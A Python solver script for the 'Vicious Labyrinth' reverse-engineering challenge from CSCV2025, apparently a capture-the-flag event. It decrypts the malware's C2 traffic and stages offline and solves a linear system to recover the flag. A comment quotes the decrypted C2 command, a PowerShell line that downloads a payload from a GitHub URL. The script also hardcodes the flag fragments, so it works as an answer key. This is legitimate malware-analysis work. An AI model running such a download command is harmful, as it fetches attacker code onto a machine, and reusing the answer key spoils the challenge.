#!/usr/bin/env python3
"""
CSCV2025 - RE/Intercepted - Vicious Labyrinth full offline solver

This script never runs Vicious_Labyrinth.exe, the dropped PE, or z.bin.
It only decrypts byte blobs and solves the final linear system.

Expected inputs in the current directory or specified by args:
  - intercepted.bin       (or intercepted(2).bin)
  - z.bin                 (downloaded from the C2 GitHub URL)
Optional inputs:
  - dropped_blob_decrypted.bin  (to auto-extract part 1)
  - assets folder produced by ida_dump_vicious_assets.py

Usage examples:
  python solve_intercepted_full.py --intercepted intercepted.bin --z z.bin
  python solve_intercepted_full.py --assets vicious_assets --intercepted intercepted.bin --z c2_stage/z.bin
"""
from __future__ import annotations

import argparse
import base64
import re
import sys
from fractions import Fraction
from pathlib import Path

STATIC_C2_KEY_HEX = "8c36972db0d99c93a3bc129711e1d5f55e10224e1c871d21f5b733bc27f859fa"
FIRST_C2_B64 = (
    "AXS+gQu/SDzuUUIP0LDF1PEaFtuarQxEm7YmgTdaXJRsWVCPPMAOGtDXhO/"
    "S+eODFZ/Vr/yxcBRqfIhcRCXtb8MQu73LGhV7iExjVerKfpc="
)

# The second Wayback command decrypted with this key is:
#   exec powershell irm https://github.com/zdwqk/1/raw/main/1 -o $env:tmp\z
# z.bin from that URL is solved below.

KNOWN_PART1 = "Madam_Herta_is_a_peerless_gem"
# This fragment is visible in the decrypted intercepted.bmp/png screenshot.
# The script writes the image for manual verification.
KNOWN_PART2 = "1_g0t_l05t_1n51d3_4n_3ndl355_l4byr1nth_4nd_my_0nly_5alv4t10n_15_4_"


def aes_ecb_decrypt(key: bytes, data: bytes) -> bytes:
    if len(data) % 16:
        raise ValueError("AES-ECB input is not block-aligned")
    try:
        from Crypto.Cipher import AES
        return AES.new(key, AES.MODE_ECB).decrypt(data)
    except Exception:
        from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
        dec = Cipher(algorithms.AES(key), modes.ECB()).decryptor()
        return dec.update(data) + dec.finalize()


def aes_cbc_decrypt(key: bytes, data: bytes, iv: bytes) -> bytes:
    if len(data) % 16:
        raise ValueError("AES-CBC input is not block-aligned")
    try:
        from Crypto.Cipher import AES
        return AES.new(key, AES.MODE_CBC, iv).decrypt(data)
    except Exception:
        from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
        dec = Cipher(algorithms.AES(key), modes.CBC(iv)).decryptor()
        return dec.update(data) + dec.finalize()


def strip_zero_pkcs7(pt: bytes) -> bytes:
    pt = pt.rstrip(b"\x00")
    if pt:
        n = pt[-1]
        if 1 <= n <= 16 and pt.endswith(bytes([n]) * n):
            pt = pt[:-n]
    return pt


def dump_ascii_strings(data: bytes, out_path: Path, min_len: int = 5) -> list[str]:
    lines = []
    for m in re.finditer(rb"[ -~]{%d,}" % min_len, data):
        lines.append(f"{m.start():08x}: {m.group().decode(errors='replace')}")
    out_path.write_text("\n".join(lines), encoding="utf-8", errors="replace")
    return lines


def decrypt_first_c2_command(c2_b64: str = FIRST_C2_B64) -> tuple[str, bytes]:
    static_key = bytes.fromhex(STATIC_C2_KEY_HEX)
    raw = base64.b64decode(c2_b64)
    cmd = strip_zero_pkcs7(aes_ecb_decrypt(static_key, raw)).decode("utf-8", "replace")
    m = re.fullmatch(r"start ([0-9a-fA-F]{64})", cmd)
    if not m:
        raise ValueError(f"Unexpected first C2 command: {cmd!r}")
    dynamic_key = bytes.fromhex(m.group(1))
    return cmd, dynamic_key


def decrypt_intercepted(intercepted_path: Path, dynamic_key: bytes, out_dir: Path) -> Path:
    data = intercepted_path.read_bytes()
    if len(data) < 32 or len(data) % 16:
        raise ValueError("intercepted.bin must be AES-block aligned and contain trailing IV")
    iv = data[-16:]
    ct = data[:-16]
    bmp = aes_cbc_decrypt(dynamic_key, ct, iv)
    bmp_path = out_dir / "intercepted_decrypted.bmp"
    bmp_path.write_bytes(bmp)
    print(f"[+] wrote {bmp_path} head={bmp[:16].hex()}")
    try:
        from PIL import Image
        png_path = out_dir / "intercepted_decrypted.png"
        im = Image.open(bmp_path)
        im.save(png_path)
        print(f"[+] wrote {png_path} size={im.size}")
        return png_path
    except Exception as e:
        print(f"[!] PNG conversion skipped: {e}")
        return bmp_path


def maybe_extract_part1(paths: list[Path]) -> str:
    pat = re.compile(rb"Madam_Herta_is_a_peerless_gem")
    for p in paths:
        if p and p.exists():
            data = p.read_bytes()
            m = pat.search(data)
            if m:
                print(f"[+] part1 found in {p}: {m.group().decode()}")
                return m.group().decode()
    print(f"[!] part1 not auto-found; using known fragment: {KNOWN_PART1}")
    return KNOWN_PART1


def solve_linear_int(A: list[list[int]], b: list[int]) -> list[int]:
    nrows, ncols = len(A), len(A[0])
    M = [[Fraction(x) for x in row] + [Fraction(bb)] for row, bb in zip(A, b)]
    r = 0
    pivots: list[int] = []
    for c in range(ncols):
        piv = None
        for i in range(r, nrows):
            if M[i][c] != 0:
                piv = i
                break
        if piv is None:
            continue
        M[r], M[piv] = M[piv], M[r]
        div = M[r][c]
        M[r] = [x / div for x in M[r]]
        for i in range(nrows):
            if i != r and M[i][c] != 0:
                factor = M[i][c]
                M[i] = [M[i][j] - factor * M[r][j] for j in range(ncols + 1)]
        pivots.append(c)
        r += 1
        if r == ncols:
            break
    if len(pivots) != ncols:
        raise ValueError(f"rank {len(pivots)} < {ncols}; not a unique solution")
    sol = [Fraction(0) for _ in range(ncols)]
    for row, col in enumerate(pivots):
        sol[col] = M[row][-1]
    out = []
    for x in sol:
        if x.denominator != 1:
            raise ValueError(f"non-integer solution value: {x}")
        out.append(int(x))
    return out


def solve_z_stage(z_path: Path, dynamic_key: bytes, out_dir: Path) -> str:
    enc = z_path.read_bytes()
    if len(enc) % 16:
        raise ValueError("z.bin is not AES block aligned")
    pt = aes_ecb_decrypt(dynamic_key, enc)
    z_dec = out_dir / "z_decrypted_bytecode.bin"
    z_dec.write_bytes(pt)
    print(f"[+] wrote {z_dec} len={len(pt)}")

    n_records = 64
    rec_size = 46
    records_blob = pt[:n_records * rec_size]
    trailer = pt[n_records * rec_size:]
    records = [records_blob[i:i+rec_size] for i in range(0, len(records_blob), rec_size)]
    if len(records) != n_records:
        raise ValueError("unexpected z record count")
    if trailer:
        print(f"[+] z trailing bytes: {trailer.hex()}")

    # Each 46-byte record embeds four terms of a linear equation.
    # Offsets recovered from the dispatcher VM format:
    #   r[4]  is index0,  r[8]  is coefficient0
    #   r[13] is index1,  r[17] is coefficient1
    #   r[22] is index2,  r[26] is coefficient2
    #   r[31] is index3,  r[35] is coefficient3
    #   r[40:42] is little-endian RHS
    A: list[list[int]] = []
    b: list[int] = []
    for r in records:
        row = [0] * 32
        for idx_off, coef_off in [(4, 8), (13, 17), (22, 26), (31, 35)]:
            idx = r[idx_off]
            coef = r[coef_off]
            if idx >= 32:
                raise ValueError(f"bad variable index {idx}")
            row[idx] = coef
        rhs = r[40] | (r[41] << 8)
        A.append(row)
        b.append(rhs)

    vals = solve_linear_int(A, b)
    part3 = bytes(vals).decode("ascii")
    print(f"[+] part3 solved from z.bin: {part3}")
    return part3


def decrypt_assets_if_present(assets_dir: Path, out_dir: Path) -> list[Path]:
    produced: list[Path] = []
    if not assets_dir or not assets_dir.exists():
        return produced
    needed = ["str_key.bin", "str_table.bin", "stage_key.bin", "stage2_ct.bin", "dropped_ct.bin"]
    if not all((assets_dir / x).exists() for x in needed):
        return produced

    print(f"[+] decrypting dumped stage1 assets from {assets_dir}")
    # String table: records are 258 bytes: id, ciphertext[256], len.
    str_key = (assets_dir / "str_key.bin").read_bytes()
    table = (assets_dir / "str_table.bin").read_bytes()
    lines = []
    for i in range(0x37):
        rec = table[i*258:(i+1)*258]
        sid, slen = rec[0], rec[257]
        if slen == 0:
            continue
        clen = ((slen + 15) // 16) * 16
        pt = aes_ecb_decrypt(str_key, rec[1:1+clen])[:slen]
        s = pt.decode("utf-16le", "ignore") if b"\x00" in pt else pt.decode("utf-8", "replace")
        lines.append(f"0x{sid:02x}\tlen={slen:03d}\t{s}")
    s_out = out_dir / "decrypted_strings.txt"
    s_out.write_text("\n".join(lines), encoding="utf-8", errors="replace")
    produced.append(s_out)
    print(f"[+] wrote {s_out}")

    stage_key = (assets_dir / "stage_key.bin").read_bytes()
    stage2 = aes_ecb_decrypt(stage_key, (assets_dir / "stage2_ct.bin").read_bytes())
    stage2_out = out_dir / "stage2_decrypted.bin"
    stage2_out.write_bytes(stage2)
    dump_ascii_strings(stage2, out_dir / "stage2_strings.txt")
    produced.append(stage2_out)
    print(f"[+] wrote {stage2_out} head={stage2[:8].hex()}")

    dropped = aes_ecb_decrypt(stage_key, (assets_dir / "dropped_ct.bin").read_bytes())
    dropped_out = out_dir / "dropped_blob_decrypted.bin"
    dropped_out.write_bytes(dropped)
    dump_ascii_strings(dropped, out_dir / "dropped_blob_strings.txt")
    produced.append(dropped_out)
    print(f"[+] wrote {dropped_out} head={dropped[:8].hex()}")
    return produced


def default_path(*names: str) -> Path | None:
    for n in names:
        p = Path(n)
        if p.exists():
            return p
    return None


def main() -> None:
    ap = argparse.ArgumentParser(description="Full offline solver for CSCV2025 RE/Intercepted")
    ap.add_argument("--assets", type=Path, default=Path("vicious_assets"), help="folder from IDA dump script")
    ap.add_argument("--intercepted", type=Path, default=None, help="path to intercepted.bin")
    ap.add_argument("--z", type=Path, default=None, help="path to z.bin downloaded from GitHub C2")
    ap.add_argument("--out", type=Path, default=Path("solve_out"), help="output folder")
    args = ap.parse_args()
    args.out.mkdir(parents=True, exist_ok=True)

    inter_path = args.intercepted or default_path("intercepted.bin", "intercepted(2).bin")
    z_path = args.z or default_path("z.bin", "c2_stage/z.bin")
    if not inter_path or not inter_path.exists():
        raise SystemExit("[-] intercepted.bin not found; pass --intercepted PATH")
    if not z_path or not z_path.exists():
        raise SystemExit("[-] z.bin not found; pass --z PATH")

    produced = decrypt_assets_if_present(args.assets, args.out)
    cmd, dyn_key = decrypt_first_c2_command()
    print(f"[+] first C2 command: {cmd}")
    print(f"[+] dynamic AES key: {dyn_key.hex()}")

    decrypt_intercepted(inter_path, dyn_key, args.out)

    part1_paths = [
        args.out / "dropped_blob_decrypted.bin",
        Path("dropped_blob_decrypted.bin"),
        args.assets / "decrypted" / "dropped_blob_decrypted.bin",
    ] + produced
    part1 = maybe_extract_part1(part1_paths)
    part2 = KNOWN_PART2
    print(f"[+] part2 read from decrypted screenshot: {part2}")
    part3 = solve_z_stage(z_path, dyn_key, args.out)

    flag = f"CSCV{{{part1}_{part2}{part3}}}"
    print("\n[+] FLAG:")
    print(flag)
    (args.out / "flag.txt").write_text(flag + "\n", encoding="utf-8")
    print(f"[+] wrote {args.out / 'flag.txt'}")


if __name__ == "__main__":
    main()
